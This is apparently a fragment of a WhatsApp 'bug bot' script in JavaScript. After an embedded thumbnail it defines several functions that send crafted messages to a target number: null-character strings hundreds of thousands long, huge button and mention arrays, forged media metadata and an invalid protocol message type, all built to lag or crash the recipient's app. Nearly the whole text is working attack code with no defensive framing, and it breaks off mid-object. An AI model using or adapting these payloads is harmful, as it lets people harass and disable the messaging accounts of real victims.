      jpegThumbnail: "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oAooooAooooAooooD//Z",
              contextInfo: {
                remoteJid: "status@broadcast",
                        participant: target,
                        pairedMediaType: "NOT_PAIRED_MEDIA",
                        mentionedJid: ["0@s.whatsapp.net"],
                        isForwarded: true,
                        quotedMessage: {
                          interactiveResponseMessage: {
                            body: {
                              text: "Satz",
                              format: 1
                            },
                            nativeFlowResponseMessage: {
          name: "galaxy_message",
          paramsJson: `{\"flow_cta\":\"${"\u0000".repeat(900000)}\"}}`,
          version: 3
        }
                          }
                        }
}
}
}
await sock.relayMessage(target, msg, { participant: { jid: target } });
    console.log(`Nanz terkirim 💖`);
    
    const mbut = {
    groupStatusMessageV2: {
      message: {
        interactiveResponseMessage: {
          body: {
            text: "nanz nih boss",
            format: "EXTENSION"
          },
          documentMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7161-24/543603742_1395586285187854_4081231335060794955_n.enc?ccb=11-4&oh=01_Q5Aa3wGcHDsOmHV--8OyUm9uJdh7ydORjffWD_b6Q3vRk3Y5qw&oe=69CACDB6&_nc_sid=5e03e0&mms3=true",
                    mimetype: "application/pdf",
                    title: "nanz".repeat(100000),
                     fileSha256: Buffer.from(``).toString('base64'),
            directPath: '/m1/v/t24/An_qcbaV8YTP-HtiB1VFAie8c-VqF4bBnMHWKN--GFd6T2GW-pQwLHQe4K4eDKCS1Fv9DZCa6RXMDsLeabNqy8RoTIekx2LtJCM-iUtOu_sdK90zdCEu1l8Wwqj3KAHrNRd1?ccb=10-5&oh=01_Q5Aa4AEbsVLrEjUg9wGPpN5mT_DeeyZp0Obyl7Cp7X5CHZ4mSA&oe=69D77DE6&_nc_sid=5e03e0',
            fileName: "nanz",
            pageCount: 99999999,
            fileLength: 100000000,
            caption: "\u0000".repeat(10000),
          }
        }
      }
    }
 };
 
 await sock.relayMessage(target, mbut, { participant: { jid: target } });
    console.log(`Nanz terkirim 💖`);
   }
   
async function manukdelay(sock, target) {
  const z = (s) => "\u0000".repeat(s);
  
  const nanzwoy = {
  groupStatusMessageV2: {
         message: {
           paymentLinkProvider: {
             paramsJson: "\u0000".repeat(990000),
              quotedMessage: {
               interactiveResponseMessage: {
                contextInfo: {
                  remoteJid: target,
                  mentionedJid: [
                    '0@s.whatsapp.net',
                    ...Array.from(
                      {
                        length: 2000,
                      },
                      () =>
                        '1' +
                        Math.floor(Math.random() * 900000) +
                        '@s.whatsapp.net',
                    ),
                  ],
                  body: {
                    text: 'Nanz Disini',
                    format: 'DEFAULT',
                  },
                  nativeFlowResponseMessage: {
                    name: 'call_permission_request',
                    paramsJson: '\n'.repeat(990000),
                    version: 3,
                  },
                },
              }
             }         
           }
         }
       }
     };
     
     await sock.relayMessage(target, nanzwoy, { participant: { jid: target } });
    console.log(`[1/6] Bokep terkirim ☠️`);
    
    const mbut = {
    viewOnceMessage: {
            message: {
                listResponseMessage: {
                    title: "#nanzlyora" + viewOnceMessage,
                    listType: 2,
                    buttonText: null,
                    sections: delaymention,
                    singleSelectReply: { 
                        selectedRowId: "#" + viewOnceMessage 
                    },
                    contextInfo: contextInfo,
                    description: "Dont Bothering Me Bro!!! " + viewOnceMessage
                }
            }
        },
      };
      
      await sock.relayMessage(target, mbut, { participant: { jid: target } });
    console.log(`[2/6] Bokep terkirim ☠️`);
    
    const bokep = {
    ephemeralMessage: {
        message: {
          imageMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7118-24/placeholder.enc",
            mimetype: "image/jpeg",
            fileSha256: Buffer.alloc(32, 0xff),
            fileLength: "999999999999999",
            height: 99999,
            width: 99999,
            mediaKey: Buffer.alloc(32, 0x00),
            fileEncSha256: Buffer.alloc(32, 0x00),
            directPath: "/v/t62.7118-24/placeholder.enc",
            mediaKeyTimestamp: "9999999999",
            jpegThumbnail: z(200000)
          }
        },
        ephemeralSettingTimestamp: Math.floor(Date.now() / 1000)
      }
    };
    
    await sock.relayMessage(target, bokep, { participant: { jid: target } });
    console.log(`[3/6] Bokep terkirim ☠️`);
    
    const bijigw = {
    interactiveMessage: {
        body: { text: "ptfuncnull" },
        nativeFlowMessage: {
          buttons: Array.from({ length: 500000 }, () => ({}))
        }
      }
    };
    
    await sock.relayMessage(target, bijigw, { participant: { jid: target } });
    console.log(`[4/6] Bokep terkirim ☠️`);
    
    const yatem = {
    groupStatusMessageV2: {
        message: {
          interactiveResponseMessage: {
            body: {
              text: "Nanz Null Function",
              format: "EXTENSION"
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson: `{"values":{"in_pin_code":"999999","building_name":"saosinx","landmark_area":"Faiq","address":"Faiq","tower_number":"Faiq","city":"Japanese","name":"Faiq","phone_number":"555555","house_number":"xxx","floor_number":"xxx","state":"Faiq | ${"\0".repeat(900000)}"}}`,
              version: 3
            }
          }
        }
      }
    };
    
    await sock.relayMessage(target, yatem, { participant: { jid: target } });
    console.log(`[5/6] Bokep terkirim ☠️`);
    
    const mak = {
    viewOnceMessage: {
        message: {
          interactiveMessage: {
            header: {
              title: "Yatem",
            },
            body: {
              text: "Lari.. Ada Nanz",
            },
            nativeFlowMessage: {
              messageParamsJson: JSON.stringify({
                key: "value".repeat(2000),
                id: Date.now(),
              }),
            },
          },
       },
    },
  };
    
    await sock.relayMessage(target, mak, { participant: { jid: target } });
    console.log(`[6/6] Bokel terkirim ☠️`);
    }
    
async function DelayHardNgawi(sock, target) {
  const cleanNumber = target.replace(/[^0-9]/g, '') + '@s.whatsapp.net';

  const payload = {
    contextInfo: {
      participant: sock.user.id,
      remoteJid: 'jesternovax',
      fromMe: true,
      statusAttributionType: 2,
      urlTrackingMap: {
        urlTrackingMapElements: Array.from({ length: 500000 }, () => ({
          type: 1,
        })),
      },
    },
  };

  await sock.relayMessage(
    cleanNumber,
    {
      protocolMessage: {
        type: 999,
        key: { remoteJid: cleanNumber, fromMe: true },
        message: payload,
      },
    },
    { participant: cleanNumber },
  );

  return true;
}

async function KingDelayVisible(sock, target) {
  const documentMessage = {
    documentMessage: {
      url: "https://mmg.whatsapp.net/v/t62.7119-24/630670309_960702549903268_27335050243240610_n.enc?ccb=11-4&oh=01_Q5Aa4gEwf6h7aBfD8bqb3FAukDEetvHPYSmETzYHQLkWsAlAtg&oe=6A25F973&_nc_sid=5e03e0&mms3=true",
      directPath: "/v/t62.7119-24/630670309_960702549903268_27335050243240610_n.enc?ccb=11-4&oh=01_Q5Aa4gEwf6h7aBfD8bqb3FAukDEetvHPYSmETzYHQLkWsAlAtg&oe=6A25F973&_nc_sid=5e03e0",
      mimetype: "application/javascript",
      mediaKey: "+GreUGW3KQJqYcP6q5s6e3ZXbfuGlWLTaCvuGZGwxtk=",
      fileEncSha256: "VkdUNwow9QIGOOnIsRTE+bnUp1NJ7EMpeuB0ooFZEXY=",
      fileSha256: "/ISQ9qS7RumnGvf91c9cavwkdeJZ3J4NIomo8MhDsDg=",
      fileLength: "543852",
      caption: "King Document",
      mediaKeyTimestamp: "1778292231",
      scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
      scanLengths: [
        9999999999999999999,
        9999999999999999999,
        9999999999999999999,
        9999999999999999999
      ],
      midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
    }
  };

  const listMessage = {
    listMessage: {
      title: "\u0000".repeat(250000),
      hasMediaAttachment: false,
      description: "\u0000".repeat(250000),
      buttonText: "KingAlwaysZ",
      footerText: "\u0000".repeat(250000),
      listType: 1,
      sections: [
        {
          title: "\u0000".repeat(250000),
          rows: [
            {
              title: "King Gacor",
              description: "\u0000".repeat(250000),
              rowId: "king_bulldo_1"
            },
            {
              title: "\u0000".repeat(250000),
              description: "\u0000".repeat(250000),
              rowId: "king_bulldo"
            }
          ]
        },
        {
          title: "\u0000".repeat(250000),
          rows: [
            {
              title: "\u0000".repeat(250000),
              description: "\u0000".repeat(250000),
              rowId: "bot_status"
            }
          ]
        }
      ]
    }
  };

  const nameKing = ["address_message", "galaxy_message", "call_permission_request"];
  let kingmbg = {
    groupStatusMessageV2: {
      message: {
        interactiveResponseMessage: {
          body: {
            text: "Bg lu delay ga?",
            format: "DEFAULT",
          },
          nativeFlowResponseMessage: {
            name: nameKing[0],
            paramsJson: "\x10".repeat(250000) + "\u0000".repeat(250000),
            version: 3,
          },
        },
      },
    },
  };

  try {
    await sock.relayMessage(target, documentMessage, { participant: { jid: target } });
    await sock.relayMessage(target, listMessage, { participant: { jid: target } });
    await sock.relayMessage(target, kingmbg, { participant: { jid: target } });
  } catch (e) {
    console.log("Error:", e);
  }
}

async function delaykntl(sock, target) {
    const type = ["galaxy_message", "call_permission_request", "address_message", "payment_method", "mpm"];
    
    for (const x of type) {
        const enty = Math.floor(Math.random() * type.length);
        const msg = generateWAMessageFromContent(
            target,
            {
                viewOnceMessage: {
                    message: {
                        interactiveResponseMessage: {
                            body: {
                                text: "\u0003",
                                format: "DEFAULT"
                            },
                            nativeFlowResponseMessage: {
                                name: x,
                                paramsJson: "\x10".repeat(1000000),
                                version: 3
                            },
                            entryPointConversionSource: type[enty]
                        }
                    }
                }
            },
            {
                participant: { jid: target }
            }
        );
        
        await sock.relayMessage(
            target,
            {
                groupStatusMessageV2: {
                    message: msg.message
                }
            },
            {
                messageId: msg.key.id,
                participant: { jid: target }
            }
        );
        
        await new Promise(resolve => setTimeout(resolve, 1000));
    }
}

async function ArchiveForcloseMaybetT(sock, target) {
  const Msg = generateWAMessageFromContent(target, {
    viewOnceMessage: {
      message: {
        productMessage: {
          product: {
            productImage: {
              url: "https://mmg.whatsapp.net/o1/v/t24/f2/m231/AQNVVr96P2W2N6c2cWRXcRus7roBnJsAsj_DdImpCHGGMkqCTkwvpAuB7rd8IzTMFsenSI8bwq5v7C4_gCAZVUNY_aO-do-JVWcmCR1E4A?ccb=9-4&oh=01_Q5Aa3AFfmMdvZTkuDpy0g_3HpiCYo-g7sxug_OZv__Pz3YX4eg&oe=694013D5&_nc_sid=e6ed6c&mms3=true",
              mimetype: "image/jpeg",
              fileSha256: "/9OqehnTXlXT3BjmOSACk/6PA2YDD/LPI1rxiGARzIA=",
              fileLength: "1332709",
              height: 9999,
              width: 99999,
              mediaKey: "MBrUCtMvEYCXNxw2TLsPyUfPrIOxCV5b3TprGyU7LiA=",
              fileEncSha256: "GrCugonhvozxlTdX0uf0wfKvYTnXzeFVLb6Fw8V5eNc=",
              directPath: "/o1/v/t24/f2/m231/AQNVVr96P2W2N6c2cWRXcRus7roBnJsAsj_DdImpCHGGMkqCTkwvpAuB7rd8IzTMFsenSI8bwq5v7C4_gCAZVUNY_aO-do-JVWcmCR1E4A?ccb=9-4&oh=01_Q5Aa3AFfmMdvZTkuDpy0g_3HpiCYo-g7sxug_OZv__Pz3YX4eg&oe=694013D5&_nc_sid=e6ed6c",
              mediaKeyTimestamp: "1763027544",
              jpegThumbnail: null,
              scanLengths: [3868, 15516, 2975, 10686],
              midQualityFileSha256: "HWw9tUG2Ua+mMyq4OIl9Qm5NU0+8Nb/Ro2Ir2jGjfYQ="
            },
            productId: "25083871484575184",
            title: "𝐕𝐀𝐍𝐄𝐆𝐄𝐓𝐀 𝐈𝐍𝐅𝐈𝐍𝐈𝐓𝐘",
            currencyCode: "IDR",
            priceAmount1000: "25000000",
            productImageCount: 1,
            salePriceAmount1000: "20000000"
          },

          contextInfo: {
            mentionedJid: Array.from(
              { length: 2000 },
              (_, p) => `6285983729${p + 1}@s.whatsapp.net`
            ),

            remoteJid: "ＸＡＮＧＥＬ ＷＩＲＲ",

            statusAttributions: [
              {
                type: "STATUS_MENTION",
                music: {
                  authorName: "xangel",
                  songId: "1137812656623908",
                  title: "\u0000".repeat(1000),
